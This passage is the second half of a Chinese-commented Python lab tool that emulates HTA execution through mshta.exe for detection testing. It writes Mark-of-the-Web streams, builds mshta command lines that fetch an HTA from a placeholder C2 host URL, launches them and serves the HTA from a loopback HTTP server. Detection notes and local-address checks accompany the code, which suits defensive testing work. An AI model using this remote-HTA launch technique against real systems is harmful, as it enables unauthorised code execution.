    except ValueError:
        # 非法区号不打印原文，只记长度便于排查
        emit_log("WARN", "zone.parse", EXIT_VERIFY, f"invalid ZoneId ignored: len={len(raw)}")
        zone_id = None
    return ZoneInfo(zone_id=zone_id, host_url=fields.get("HostUrl", ""),
                    referrer_url=fields.get("ReferrerUrl", ""), source=source)

def zone_stream_path(hta_file: str) -> str:
    """返回 NTFS 备用数据流路径 <HTA_FILE>:Zone.Identifier。"""
    return hta_file + ":Zone.Identifier"

def read_zone_identifier(hta_file: str) -> ZoneInfo:
    """读取 HTA 文件的 Zone.Identifier 流；非 Windows 或缺失返回 source=none。"""
    # 备用数据流只在 Windows/NTFS 上有意义，其他平台不把 ':' 当文件名解析
    if sys.platform != "win32":
        return ZoneInfo(None, source="unsupported")
    stream = zone_stream_path(hta_file)
    try:
        with open(stream, "r", encoding="utf-8", errors="replace") as handle:
            # 只读前 4096 字节，Zone.Identifier 正常仅数行文本
            text = handle.read(4096)
    except FileNotFoundError:
        # 无备用数据流表示文件不带 Mark-of-the-Web
        return ZoneInfo(None, source="none")
    except PermissionError:
        emit_log("WARN", "zone.inspect", EXIT_PERM, "zone.Identifier read denied")
        return ZoneInfo(None, source="denied")
    except OSError:
        return ZoneInfo(None, source="none")
    info = zone_from_text(text, source="ads")
    prompt, label = classify_zone(info.zone_id)
    # 记录区号与是否预期提示，不输出 HostUrl 的完整查询串
    emit_log("INFO", "zone.inspect", EXIT_OK,
             f"zone.Identifier found: zone={label} prompt={'1' if prompt else '0'}")
    return info

def write_zone_identifier(hta_file: str, zone_id: int, host_url: str) -> None:
    """在隔离靶场为自建 HTA 写入 Zone.Identifier 流；仅 Windows/NTFS 可用。"""
    if sys.platform != "win32":
        raise CheckError(EXIT_ARG, "E_ARG", "--mark-zone 仅支持 Windows NTFS 备用数据流")
    # HostUrl 只写回环/私网来源，拒绝把外部地址写进测试流
    if not _local_url_ok(host_url):
        raise CheckError(EXIT_ARG, "E_ARG", "Zone.Identifier 的 HostUrl 必须是本地地址")
    content = f"[ZoneTransfer]\r\nZoneId={zone_id}\r\nHostUrl={host_url}\r\n"
    try:
        # 写入同目录文件的 :Zone.Identifier 流，不创建额外普通文件
        with open(zone_stream_path(hta_file), "w", encoding="utf-8", newline="") as handle:
            handle.write(content)
    except PermissionError as exc:
        raise CheckError(EXIT_PERM, "E_PERM", "写入 Zone.Identifier 被拒") from exc
    except OSError as exc:
        raise CheckError(EXIT_INTERNAL, "E_INTERNAL", "写入 Zone.Identifier 失败") from exc
    emit_log("INFO", "zone.written", EXIT_OK, f"Zone.Identifier written: ZoneId={zone_id}")
```

条件：见卡头前提；读取与写入仅作用于 `<HTA_FILE>` 自身；`--mark-zone` 需 Windows NTFS 且与 `--write` 同时使用；非 Windows 写入按 `E_ARG(1)` 拒绝，权限被拒按 `E_PERM(4)`，其他 I/O 失败按 `E_INTERNAL(2)`。
检测/噪声：读取/写入 `:Zone.Identifier` 是普通文件流访问，主机审计或 EDR 上表现为对 `<HTA_FILE>` 备用数据流的读写；不产生网络与子进程；`zone.inspect` 只记区号与提示标记，`zone.written` 只记区号。

### 9. mshta 启动命令行构造、进程启动与失败映射

本段实现 `basename_any`（兼容两种路径分隔符）、`url_host_literal`、`build_hta_url`、`build_mshta_argv`、`map_launch_oserror`、`classify_mshta_exit` 与 `launch_mshta`。`build_mshta_argv` 生成 `mshta.exe <HTA_FILE>`（local）或 `mshta.exe "http://<C2_HOST>:<LOCAL_PORT>/<FILE>.hta"`（url）；`launch_mshta` 在 Windows 校验本地文件存在、在本地目标前读取 `Zone.Identifier` 并在预期提示时记 WARN，随后记录 `launch.cmd` 并调用 `subprocess.run`；超时映射 `E_TIMEOUT(2)`，WinError 1260 映射策略拦截 `E_PERM(4)` 并记 `launch.blocked`，WinError 2 映射 `E_NOT_FOUND(1)`，非 0 退出码映射 `E_INTERNAL(2)`。

```python
# hta_launch_check.py 第 9/12 段：mshta 启动命令行构造、进程启动与失败映射
def basename_any(path: str) -> str:
    """兼容 Windows 与 POSIX 分隔符取文件名，用于构造服务路由与 URL。"""
    return re.split(r"[\\/]", path.rstrip("\\/"))[-1]

def url_host_literal(host: str) -> str:
    """IPv6 字面量在 URL 中需要加方括号；IPv4 与主机名原样返回。"""
    return f"[{host}]" if ":" in host and not host.startswith("[") else host

def build_hta_url(cfg: Config) -> str:
    """构造远程启动 URL：http://<C2_HOST>:<LOCAL_PORT>/<FILE>.hta。"""
    return f"http://{url_host_literal(cfg.c2_host)}:{cfg.local_port}/{basename_any(cfg.hta_file)}"

def build_mshta_argv(cfg: Config, target: str) -> list[str]:
    """构造 mshta.exe 参数：本地文件或 HTTP URL 两种启动形态。"""
    if target == "local":
        return ["mshta.exe", cfg.hta_file]
    if target == "url":
        return ["mshta.exe", build_hta_url(cfg)]
    raise CheckError(EXIT_ARG, "E_ARG", "target 只能是 local 或 url")

def map_launch_oserror(winerror: int | None) -> tuple[int, str, str]:
    """把 CreateProcess 失败映射为 D02 退出码/短码/原因；1260 表示策略拦截。"""
    if winerror == 1260:
        # ERROR_ACCESS_DISABLED_BY_POLICY：AppLocker/SRP 拒绝执行 mshta.exe
        return EXIT_PERM, "E_PERM", "blocked by AppLocker or SRP policy"
    if winerror == 2:
        # ERROR_FILE_NOT_FOUND：PATH 中找不到 mshta.exe
        return EXIT_ARG, "E_NOT_FOUND", "mshta.exe not found"
    if winerror == 5:
        # ERROR_ACCESS_DENIED：ACL、安全软件或受限令牌拒绝创建进程
        return EXIT_PERM, "E_PERM", "access denied launching mshta.exe"
    # 其余错误统一归 E_INTERNAL(2)，不泄漏系统错误原文
    return EXIT_INTERNAL, "E_INTERNAL", "mshta launch failed"

def classify_mshta_exit(returncode: int) -> tuple[int, str]:
    """mshta.exe 退出码分类：0 视为成功，非 0 归内部/脚本失败。"""
    if returncode == 0:
        return EXIT_OK, "E_OK"
    return EXIT_INTERNAL, "E_INTERNAL"

def launch_mshta(cfg: Config, target: str, timeout_seconds: int) -> int:
    """在 Windows 隔离靶场启动 mshta.exe 并记录命令、退出与拦截分支。"""
    if sys.platform != "win32":
        raise CheckError(EXIT_ARG, "E_ARG", "--launch 仅支持 Windows")
    # 先按 PATH 解析 mshta.exe，缺失时在启动前失败而不是误报成功
    exe = shutil.which("mshta.exe") or shutil.which("mshta")
    if not exe:
        raise CheckError(EXIT_ARG, "E_NOT_FOUND", "mshta.exe not found in PATH")
    argv = build_mshta_argv(cfg, target)
    # 本地文件目标必须已存在；URL 目标由 mshta 自行请求，不要求本地落盘
    if target == "local" and not os.path.isfile(cfg.hta_file):
        raise CheckError(EXIT_ARG, "E_NOT_FOUND", "local HTA file not found; run --write first")
    if target == "local":
        info = read_zone_identifier(cfg.hta_file)
        prompt, label = classify_zone(info.zone_id)
        if prompt:
            # ZoneId 3/4 预期出现安全提示；无人值守时可能阻塞到 --timeout
            emit_log("WARN", "zone.prompt_expected", EXIT_OK,
                     f"Mark-of-the-Web zone={label} may show security prompt; "
                     "unattended wait uses --timeout")
    # 用解析后的绝对路径替换 argv[0]，命令行展示保持可读
    argv[0] = exe
    emit_log("INFO", "launch.cmd", EXIT_OK, "mshta command: " + subprocess.list2cmdline(argv))
    try:
        completed = subprocess.run(argv, timeout=timeout_seconds, check=False)
    except subprocess.TimeoutExpired as exc:
        # 等待超时通常来自安全提示对话框或脚本挂起，按 E_TIMEOUT(2) 退出
        emit_log("ERROR", "launch.timeout", 2,
                 f"mshta did not exit within {timeout_seconds}s (security prompt or blocking dialog?)")
        raise CheckError(2, "E_TIMEOUT", "mshta launch timed out") from exc
    except OSError as exc:
        winerror = getattr(exc, "winerror", None)
        code, short, reason = map_launch_oserror(winerror)
        # 1260 单独记 launch.blocked 便于与检测规则中的 AppLocker 8004 对齐
        event_name = "launch.blocked" if winerror == 1260 else "launch.failed"
        emit_log("ERROR", event_name, code, reason,
                 err=f"{short}: winerror={winerror if winerror is not None else exc.errno}")
        raise CheckError(code, short, reason) from exc
    code, short = classify_mshta_exit(completed.returncode)
    if code != EXIT_OK:
        # 非 0 退出（脚本错误或启动失败）不当作成功
        emit_log("WARN", "launch.exit", code, f"mshta exited with code {completed.returncode}")
        raise CheckError(code, short, f"mshta exit code {completed.returncode}")
    emit_log("INFO", "launch.exit", EXIT_OK, "mshta exited normally")
    return EXIT_OK
```

条件：见卡头前提；`--launch` 只在 Windows 调用 PATH 中的 `mshta.exe`，对本地目标要求文件已存在且命令为自编测试命令，对 URL 目标要求主机为回环/私网；`--timeout` 为等待上限，超时按 `E_TIMEOUT(2)` 返回；被 AppLocker/SRP 拒绝时 `CreateProcess` 返回 WinError 1260，映射 `E_PERM(4)`。
检测/噪声：成功启动产生 Sysmon 1 / 4688 的 `mshta.exe` 进程创建与命令行，本地目标带 `ZoneId` 3/4 时可能出现安全提示对话框并导致进程等待超时；`launch.cmd` 只记录程序自身构造的命令行，不含配置原文；被策略拦截时不产生 `mshta.exe` 进程，AppLocker 侧以事件 8004 为准；`subprocess.run` 超时会终止 `mshta.exe` 进程，但不会回收它已启动的 `cmd`/`powershell` 等子进程，需在收尾核对。

### 10. 回环测试 HTTP 服务处理器与服务生命周期

本段用 Python 标准库实现隔离靶场测试服务：`LabServerState` 保存 HTA 路由、HTA 字节、`/payload.txt` 标记载荷与请求计数；`make_handler` 生成只响应 GET/HEAD 的处理器（其他方法 405，未匹配路由 404），在锁内递增计数并按 D02 记录 `http.request`（含 `remote_addr`、`bytes` 与截断的 User-Agent，不记查询串）；`LabHtaServer` 支持快速复用端口；`start_lab_server` 只绑定 `<LISTEN_HOST>:<LOCAL_PORT>`（绑定失败归 `E_PERM(4)`），`wait_lab_requests` 等待达到 `--max-requests` 或超时抛 `E_TIMEOUT(2)`（0 表示持续服务到 Ctrl+C），`stop_lab_server` 关闭服务并记请求总数。

```python
# hta_launch_check.py 第 10/12 段：回环测试 HTTP 服务处理器与服务生命周期
@dataclass
class LabServerState:
    """回环测试服务共享状态：路由、响应字节、请求计数与互斥锁。"""

    hta_route: str
    hta_bytes: bytes
    payload_route: str
    payload_bytes: bytes
    count: int = 0
    lock: threading.Lock = field(default_factory=threading.Lock)

def make_handler(state: LabServerState) -> type[http.server.BaseHTTPRequestHandler]:
    """生成绑定到 state 的请求处理器类；只响应 GET/HEAD，其余方法 405。"""

    class LabHtaHandler(http.server.BaseHTTPRequestHandler):
        server_version = "CSKF-Lab-HTA/1.0"
        protocol_version = "HTTP/1.1"

        def log_message(self, fmt: str, *args: Any) -> None:
            # 关闭 BaseHTTPRequestHandler 默认 stderr 文本日志，统一改用 JSON Lines
            return

        def _respond(self, status: int, content_type: str, body: bytes,
                     head_only: bool) -> None:
            """写状态行、长度头与响应体；HEAD 只发头部不发正文。"""
            self.send_response(status)
            self.send_header("Content-Type", content_type)
            self.send_header("Content-Length", str(len(body)))
            self.send_header("Cache-Control", "no-store")
            self.send_header("Connection", "close")
            # 显式关闭连接，避免 HTTP/1.1 保持连接等待下一个请求
            self.close_connection = True
            self.end_headers()
            if not head_only and body:
                self.wfile.write(body)

        def _dispatch(self, method: str, head_only: bool) -> None:
            """按路径分发 HTA 与标记载荷，并记录 http.request 事件。"""
            parts = urllib.parse.urlsplit(self.path)
            route = parts.path
            # 方法、路由与响应体三选一，其他方法与非白名单路径返回错误状态
            if method not in ("GET", "HEAD"):
                status, content_type, body = 405, "text/plain; charset=utf-8", b"method not allowed\n"
            elif route == state.hta_route:
                status, content_type, body = 200, "text/html; charset=utf-8", state.hta_bytes
            elif route == state.payload_route:
                status, content_type, body = 200, "text/plain; charset=utf-8", state.payload_bytes
            else:
                status, content_type, body = 404, "text/plain; charset=utf-8", b"not found\n"
            # 请求计数在锁内递增，供 wait_lab_requests 判断是否达到 --max-requests
            with state.lock:
                state.count += 1
            # User-Agent 截断到 128 字符，避免异常头放大日志
            user_agent = self.headers.get("User-Agent", "")[:128]
            peer = f"{self.client_address[0]}:{self.client_address[1]}"
            emit_log("INFO", "http.request", EXIT_OK,
                     f"{method} {route} status={status} ua={user_agent}",
                     remote_addr=peer, bytes_count=len(body) if status == 200 else 0)
            try:
                self._respond(status, content_type, body, head_only)
            except (BrokenPipeError, ConnectionResetError):
                # 客户端提前断开（如 mshta 关闭）不改变服务端退出码
                emit_log("DEBUG", "http.peer_closed", EXIT_OK,
                         "client closed connection early")

        def do_GET(self) -> None:
            self._dispatch("GET", False)

        def do_HEAD(self) -> None:
            self._dispatch("HEAD", True)

        def do_POST(self) -> None:
            self._dispatch("POST", False)

        def do_PUT(self) -> None:
            self._dispatch("PUT", False)

        def do_DELETE(self) -> None:
            self._dispatch("DELETE", False)

    return LabHtaHandler

class LabHtaServer(http.server.ThreadingHTTPServer):
    """回环测试 HTTP 服务：守护线程处理请求，允许快速重启绑定同一端口。"""

    daemon_threads = True
    allow_reuse_address = True

def start_lab_server(cfg: Config, hta_bytes: bytes) -> tuple[LabHtaServer, threading.Thread, LabServerState]:
    """在 listen_host:local_port 启动回环测试服务并返回服务、线程与状态。"""
    # 服务端固定提供 <HTA_FILE> 文件名路由与 /payload.txt 标记载荷
    route = "/" + basename_any(cfg.hta_file)
    payload = b"cskf-lab-marker\n"
    if len(payload) > MAX_PAYLOAD_BYTES:
        raise CheckError(EXIT_VERIFY, "E_VERIFY", "payload marker exceeds limit")
    state = LabServerState(hta_route=route, hta_bytes=hta_bytes,
                           payload_route="/payload.txt", payload_bytes=payload)
    handler = make_handler(state)
    # IPv6 字面量绑定需要 AF_INET6，其余使用 AF_INET
    family = socket.AF_INET6 if ":" in cfg.listen_host else socket.AF_INET
    class BoundServer(LabHtaServer):
        address_family = family
    try:
        server = BoundServer((cfg.listen_host, cfg.local_port), handler)
    except OSError as exc:
        # 端口占用或绑定被拒按 D02 归 E_PERM(4)，不打印原始 errno 文本
        reason = "address in use" if exc.errno == errno.EADDRINUSE else "bind denied"
        raise CheckError(EXIT_PERM, "E_PERM", f"loopback server bind failed: {reason}") from exc
    # 后台线程运行 serve_forever，主线程继续启动 mshta 或等待请求
    thread = threading.Thread(target=server.serve_forever, kwargs={"poll_interval": 0.1},
                              daemon=True, name="cskf-lab-http")
    thread.start()
    emit_log("INFO", "server.listen", EXIT_OK,
             f"loopback server listening on http://{url_host_literal(cfg.listen_host)}:"
             f"{cfg.local_port} routes={route},/payload.txt")
    return server, thread, state

def wait_lab_requests(state: LabServerState, max_requests: int, timeout_seconds: int) -> None:
    """等待收到 max_requests 个请求；0 表示持续运行到 Ctrl+C，超时抛 E_TIMEOUT(2)。"""
    if max_requests == 0:
        # 持续服务模式由 Ctrl+C 结束，主循环周期性让出 CPU
        while True:
            time.sleep(0.2)
    deadline = time.monotonic() + timeout_seconds
    while time.monotonic() < deadline:
        with state.lock:
            count = state.count
        if count >= max_requests:
            return
        time.sleep(0.05)
    # 超时仍未收到预期请求数：记 ERROR 并按 E_TIMEOUT(2) 拒绝
    with state.lock:
        count = state.count
    emit_log("ERROR", "server.timeout", 2,
             f"expected {max_requests} requests, received {count} in {timeout_seconds}s")
    raise CheckError(2, "E_TIMEOUT", f"loopback server received {count}/{max_requests} requests")

def stop_lab_server(server: LabHtaServer, thread: threading.Thread,
                    state: LabServerState) -> None:
    """停止回环测试服务并关闭监听套接字，记录最终请求计数。"""
    server.shutdown()
    server.server_close()
    # 等待服务线程退出，避免进程结束前仍有日志写入
    thread.join(timeout=2)
    emit_log("INFO", "server.stop", EXIT_OK, f"loopback server stopped: requests={state.count}")
```

条件：见卡头前提；服务只绑定回环或私网地址与 `<LOCAL_PORT>`，绑定失败（端口占用、权限不足）退出 4（`E_PERM`）；`--max-requests` 大于 0 时在 `--timeout` 内未收满按退出 2（`E_TIMEOUT`），为 0 时持续运行到 Ctrl+C；fetch 变体完整链为 `GET /<FILE>.hta` 与 `GET /payload.txt` 两次请求，run/vbscript 变体只请求前者。
检测/噪声：服务端产生监听套接字与本机 HTTP 请求（主机防火墙/EDR 可见回环监听与连接），日志记录 `server.listen`、`http.request`（含 `remote_addr` 与响应字节数）与 `server.stop`；仅用于隔离靶场，不绑定公网地址，不提供 TLS；`http.request` 不记录请求头其他字段与查询串。

### 11. 离线自检：配置校验、Zone 判定与启动命令断言

本段实现 `require` 与 `expect_check`/`expect_verify`/`expect_arg` 断言辅助，以及 `selftest_templates` 与 `selftest_config_and_models` 的第一部分：逐个变体生成 HTA 并校验 `APPLICATIONNAME`、URL 集合与脚本非空；用含双引号与反斜杠的测试命令验证转义后仍通过校验；验证被篡改的 `WINDOWSTATE`、注入非本地 URL（`http://lab.invalid/payload.txt`）与残留 `<APP_NAME>` 占位符均按 `E_VERIFY(3)` 拒绝；随后校验非法字段、`local_port` 类型与越界、Zone.Identifier 模型判定（3/4 提示、2/无流不提示）、本地/URL 启动命令与 WinError 映射（1260→4、2→1、5→4、其他→2）。

```python
# hta_launch_check.py 第 11/12 段：离线自检：配置校验、Zone 判定与启动命令断言
def require(condition: bool, detail: str) -> None:
    """自检断言：失败抛 CheckError(E_VERIFY)，不使用会被 -O 移除的 assert。"""
    if not condition:
        raise CheckError(EXIT_VERIFY, "E_VERIFY", f"自检断言失败：{detail}")

def expect_check(fn: Callable[[], Any], code: int, detail: str) -> None:
    """断言调用抛 CheckError 且退出码等于期望值。"""
    try:
        fn()
    except CheckError as exc:
        require(exc.code == code, f"{detail}: expected code {code}, got {exc.code}")
        return
    raise CheckError(EXIT_VERIFY, "E_VERIFY", f"自检断言失败：{detail} 未抛错")

def expect_verify(fn: Callable[[], Any], detail: str) -> None:
    """断言调用按 E_VERIFY(3) 拒绝。"""
    expect_check(fn, EXIT_VERIFY, detail)

def expect_arg(fn: Callable[[], Any], detail: str) -> None:
    """断言调用按 E_ARG(1) 拒绝。"""
    expect_check(fn, EXIT_ARG, detail)

def selftest_templates(cfg: Config) -> None:
    """离线校验三种模板的生成、解析字段、URL 与篡改拒绝分支。"""
    # 1) 三种变体逐个生成并校验调用特征；fetch 必须带本地 payload_url，其余不带 URL
    for variant in ("run", "fetch", "vbscript"):
        variant_cfg = replace(cfg, variant=variant)
        text = build_hta(variant_cfg)
        report = validate_hta_text(text, variant_cfg)
        require(report.attributes.get("APPLICATIONNAME") == cfg.app_name,
                f"{variant} APPLICATIONNAME")
        if variant == "fetch":
            require(cfg.payload_url in report.urls, "fetch 缺少 payload_url")
        else:
            require(not report.urls, f"{variant} 不应含 URL")
        require(report.script_bytes > 0, f"{variant} 脚本为空")
        emit_log("DEBUG", "selftest.variant", EXIT_OK, f"variant {variant} ok")
    # 2) 命令含双引号与反斜杠时转义为 \" 与 \\ 后仍能通过静态校验
    tricky_cfg = replace(
        cfg, variant="run",
        command='cmd.exe /c echo "cskf lab" > "%TEMP%\\cskf-hta-marker.txt"')
    tricky_text = build_hta(tricky_cfg)
    validate_hta_text(tricky_text, tricky_cfg)
    require('\\"' in tricky_text and "\\\\" in tricky_text, "命令转义失败")
    # 3) 篡改 WINDOWSTATE、注入非本地 URL、残留占位符都必须被校验拒绝
    tampered = build_hta(replace(cfg, variant="run")).replace(
        'WINDOWSTATE="minimize"', 'WINDOWSTATE="hidden"')
    expect_verify(lambda: validate_hta_text(tampered, cfg), "非法 WINDOWSTATE")
    fetch_cfg = replace(cfg, variant="fetch")
    bad_url_text = build_hta(fetch_cfg).replace(cfg.payload_url, "http://lab.invalid/payload.txt")
    expect_verify(lambda: validate_hta_text(bad_url_text, fetch_cfg), "非本地 URL")
    leftover = build_hta(replace(cfg, variant="run")).replace(
        "</body>", "<APP_NAME></body>")
    expect_verify(lambda: validate_hta_text(leftover, cfg), "未替换占位符")

def selftest_config_and_models(cfg: Config) -> None:
    """离线校验配置校验分支、Zone.Identifier 判定与 mshta 启动命令/失败映射。"""
    # 1) 非法字段值必须按 E_ARG(1) 拒绝：覆盖主机、URL、命令、文件名与枚举
    base = {
        "app_name": cfg.app_name, "hta_file": cfg.hta_file,
        "payload_url": cfg.payload_url, "command": cfg.command,
        "c2_host": cfg.c2_host, "listen_host": cfg.listen_host,
        "variant": cfg.variant, "log_level": cfg.log_level,
    }
    bad_cases = [
        ("app_name", "bad name"),
        ("hta_file", "./out/app.txt"),
        ("payload_url", "ftp://127.0.0.1/payload.txt"),
        ("payload_url", "http://lab.invalid/payload.txt"),
        ("payload_url", "http://lab-user@127.0.0.1/payload.txt"),
        ("command", "cmd.exe /c echo </script>"),
        ("c2_host", "lab.invalid"),
        ("listen_host", "lab.invalid"),
        ("variant", "hta"),
        ("log_level", "TRACE"),
    ]
    for field_name, bad_value in bad_cases:
        values = dict(base)
        values[field_name] = bad_value
        expect_arg(lambda values=values: validate_config_values(values),
                   f"{field_name}={bad_value}")
    # local_port：命令行合法值可用，越界 E_ARG，JSON 类型不符 E_VERIFY
    require(merge_port({"local_port": "8081"}, {}) == 8081, "local_port 命令行")
    expect_arg(lambda: merge_port({}, {"local_port": 0}), "local_port 越界")
    expect_verify(lambda: merge_port({}, {"local_port": "8080"}), "local_port 类型")
    # 2) Zone.Identifier 文本解析与安全提示判定
    zone3 = zone_from_text("[ZoneTransfer]\r\nZoneId=3\r\nHostUrl=http://127.0.0.1:8080/app.hta\r\n")
    require(zone3.zone_id == 3 and classify_zone(zone3.zone_id) == (True, "internet"),
            "ZoneId=3")
    zone2 = zone_from_text("[ZoneTransfer]\r\nZoneId=2\r\n")
    require(zone2.zone_id == 2 and classify_zone(zone2.zone_id) == (False, "intranet"),
            "ZoneId=2")
    require(classify_zone(None) == (False, "local"), "无 ADS")
    require(classify_zone(4) == (True, "restricted"), "ZoneId=4")
    # 3) 启动命令：本地文件与 URL 两种形态，非法 target 按 E_ARG 拒绝
    local_argv = build_mshta_argv(cfg, "local")
    require(local_argv[0] == "mshta.exe" and local_argv[1] == cfg.hta_file, "本地启动命令")
    url_argv = build_mshta_argv(cfg, "url")
    require(url_argv[0] == "mshta.exe" and url_argv[1] == build_hta_url(cfg), "URL 启动命令")
    require(build_hta_url(cfg).startswith("http://"), "URL 形态")
    expect_arg(lambda: build_mshta_argv(cfg, "other"), "非法 target")
    # 4) 失败码映射：1260 策略拦截、2 不存在、5 拒绝访问、其他内部错误、非 0 退出
    require(map_launch_oserror(1260)[:2] == (EXIT_PERM, "E_PERM"), "1260 映射")
    require(map_launch_oserror(2)[:2] == (EXIT_ARG, "E_NOT_FOUND"), "2 映射")
    require(map_launch_oserror(5)[:2] == (EXIT_PERM, "E_PERM"), "5 映射")
    require(map_launch_oserror(32)[:2] == (EXIT_INTERNAL, "E_INTERNAL"), "其他映射")
    require(classify_mshta_exit(0) == (EXIT_OK, "E_OK"), "退出码 0")
    require(classify_mshta_exit(1)[0] == EXIT_INTERNAL, "退出码非 0")

def run_selftest(cfg: Config) -> int:
    """运行全部离线自检：不写文件、不监听端口、不启动 mshta.exe。"""
    emit_log("INFO", "selftest.begin", EXIT_OK, "offline hta launch self-check")
    selftest_templates(cfg)
    selftest_config_and_models(cfg)
    emit_log("INFO", "selfcheck.ok", EXIT_OK,
             "offline hta self-check passed (no network, no mshta)")
    print(f"self-check ok: variants=3 app={cfg.app_name} variant={cfg.variant} "
          f"local_port={cfg.local_port} writes=0 network=0")
    return EXIT_OK
```

条件：见卡头前提；`--selftest` 只在内存生成、解析与断言，不调用 `--write`/`--serve`/`--launch` 路径，不访问文件系统（除配置读取）与网络；测试字符串中的 `lab.invalid` 为保留无效域名，仅用于验证非本地主机拒绝分支，不发起解析或连接。
检测/噪声：本段仅产生 `stderr` JSON Lines（`selftest.begin`、DEBUG 级 `selftest.variant`、`selfcheck.ok`）与一行 `stdout` 摘要；不写文件、不监听端口、不启动 `mshta.exe`；断言失败按 `E_VERIFY(3)` 经 `main` 记 `fatal`。

### 12. 动作执行、入口 main 与异常兜底

本段实现 `write_hta_file`、`apply_zone_marker`、`execute` 与 `main`：`write_hta_file` 先生成并校验 HTA，拒绝把目录当作目标、已存在文件需 `--force`，创建父目录后写入并记 `hta.written`；`apply_zone_marker` 仅在 `--mark-zone` 指定时写测试流并在预期提示时记 WARN；`execute` 收集 `--selftest`/`--write`/`--serve`/`--launch` 动作（全未指定时默认自检），在动作前检查 `--launch`、`--mark-zone` 的 Windows 与组合约束，未 `--write` 时只在内存生成供服务/启动使用，`try/finally` 保证回环服务在启动失败时也被停止；`main` 解析参数、`--help` 打印用法退出 0、加载配置并调用 `execute`，把 `CheckError` 转为对应退出码（1–4）与 `fatal` 日志，`KeyboardInterrupt` 记 `interrupted` 返回 0，其他未预期异常只记异常类名并按 `E_INTERNAL(2)` 返回 2。

```python
# hta_launch_check.py 第 12/12 段：动作执行与入口 main
def write_hta_file(cfg: Config, opts: CliOptions) -> bytes:
    """生成并校验 HTA 后写入 hta_file；已存在需 --force；返回写入的 UTF-8 字节。"""
    text = build_hta(cfg)
    # 写盘前执行完整静态校验，避免把未通过校验的模板落到磁盘
    validate_hta_text(text, cfg)
    data = text.encode("utf-8")
    path = pathlib.Path(cfg.hta_file)
    if path.is_dir():
        raise CheckError(EXIT_ARG, "E_ARG", "目标 HTA 路径是目录")
    if path.exists() and not opts.force:
        raise CheckError(EXIT_ARG, "E_ARG", "目标 HTA 已存在；覆盖需加 --force")
    try:
        parent = path.parent
        # 相对路径仅有父目录名时才创建，"." 与空串表示当前目录
        if str(parent) not in ("", "."):
            parent.mkdir(parents=True, exist_ok=True)
        path.write_bytes(data)
    except PermissionError as exc:
        raise CheckError(EXIT_PERM, "E_PERM", "写入 HTA 文件被拒") from exc
    except OSError as exc:
        raise CheckError(EXIT_INTERNAL, "E_INTERNAL", "写入 HTA 文件失败") from exc
    emit_log("INFO", "hta.written", EXIT_OK,
             f"hta written: variant={cfg.variant} app={cfg.app_name} bytes={len(data)}")
    return data

def apply_zone_marker(cfg: Config, opts: CliOptions) -> None:
    """按 --mark-zone 为刚写入的 HTA 写入 Zone.Identifier，模拟下载来源标记。"""
    if opts.mark_zone < 0:
        return
    # 写测试流前再次确认目标文件存在（--write 成功时必然存在）
    if not os.path.isfile(cfg.hta_file):
        raise CheckError(EXIT_ARG, "E_NOT_FOUND", "写 Zone.Identifier 前需先用 --write 生成 HTA")
    # HostUrl 使用回环服务地址，保持与本地测试一致且不含外部主机
    host_url = (f"http://{url_host_literal(cfg.listen_host)}:{cfg.local_port}/"
                f"{basename_any(cfg.hta_file)}")
    write_zone_identifier(cfg.hta_file, opts.mark_zone, host_url)
    prompt, label = classify_zone(opts.mark_zone)
    if prompt:
        emit_log("WARN", "zone.prompt_expected", EXIT_OK,
                 f"ZoneId={opts.mark_zone} ({label})：直接启动本地 HTA 预期出现安全提示")

def execute(cfg: Config, opts: CliOptions) -> int:
    """按动作开关编排：自检、写出 HTA、回环服务与 mshta 启动。"""
    # 动作顺序固定为自检 → 写文件 → 启动服务 → 启动 mshta → 等待请求
    actions = [name for name in ("selftest", "write", "serve", "launch")
               if getattr(opts, name)]
    if not actions:
        # 未指定任何动作时默认只做离线自检，不写文件、不监听
        opts.selftest = True
        actions = ["selftest"]
    if "launch" in actions and sys.platform != "win32":
        raise CheckError(EXIT_ARG, "E_ARG", "--launch 仅支持 Windows")
    if opts.mark_zone >= 0:
        if not opts.write:
            raise CheckError(EXIT_ARG, "E_ARG", "--mark-zone 需与 --write 同时使用")
        if sys.platform != "win32":
            raise CheckError(EXIT_ARG, "E_ARG", "--mark-zone 仅支持 Windows NTFS 备用数据流")
    result = EXIT_OK
    if opts.selftest:
        result = run_selftest(cfg)
    hta_bytes: bytes | None = None
    if opts.write:
        hta_bytes = write_hta_file(cfg, opts)
        apply_zone_marker(cfg, opts)
    if opts.serve or opts.launch:
        # 服务与启动共用同一份已校验 HTA；未 --write 时只在内存生成，不落盘
        if hta_bytes is None:
            text = build_hta(cfg)
            validate_hta_text(text, cfg)
            hta_bytes = text.encode("utf-8")
    server_bundle: tuple[LabHtaServer, threading.Thread, LabServerState] | None = None
    try:
        if opts.serve:
            server_bundle = start_lab_server(cfg, hta_bytes or b"")
        if opts.launch:
            # 启动 mshta；策略拦截、超时或文件缺失在 finally 中先停服务再抛出
            result = launch_mshta(cfg, opts.target, opts.timeout_seconds)
        if opts.serve and server_bundle is not None:
            # 等待请求计数达到 --max-requests；超时按 E_TIMEOUT(2)
            wait_lab_requests(server_bundle[2], opts.max_requests, opts.timeout_seconds)
    finally:
        if server_bundle is not None:
            # 无论启动成功、失败还是超时，都停止回环服务并释放端口
            stop_lab_server(*server_bundle)
    return result

def main(argv: list[str]) -> int:
    """程序入口：解析参数、加载配置并执行动作；统一把异常转为 D02 退出码。"""
    try:
        opts = parse_args(argv)
        # --help 只打印用法，不读配置、不触发任何文件或网络操作
        if opts.help:
            print(USAGE)
            return EXIT_OK
        # 先完成四层配置合并与校验，再按动作开关执行
        cfg = load_runtime_config(opts)
        return execute(cfg, opts)
    except CheckError as exc:
        # 受控错误按自带退出码与短码输出 fatal，不打印配置原文与凭据
        emit_log("ERROR", "fatal", exc.code, "aborted", err=f"{exc.short}: {exc.detail}")
        return exc.code
    except KeyboardInterrupt:
        # 交互中断（如持续回环服务）按正常停止处理
        emit_log("INFO", "interrupted", EXIT_OK, "interrupted by user")
        return EXIT_OK
    except Exception as exc:
        # 未预期异常只记异常类名，按 E_INTERNAL(2) 兜底，不输出异常正文
        emit_log("ERROR", "fatal", EXIT_INTERNAL, "aborted: unexpected exception",
                 err=exc.__class__.__name__)
        return EXIT_INTERNAL

if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
```

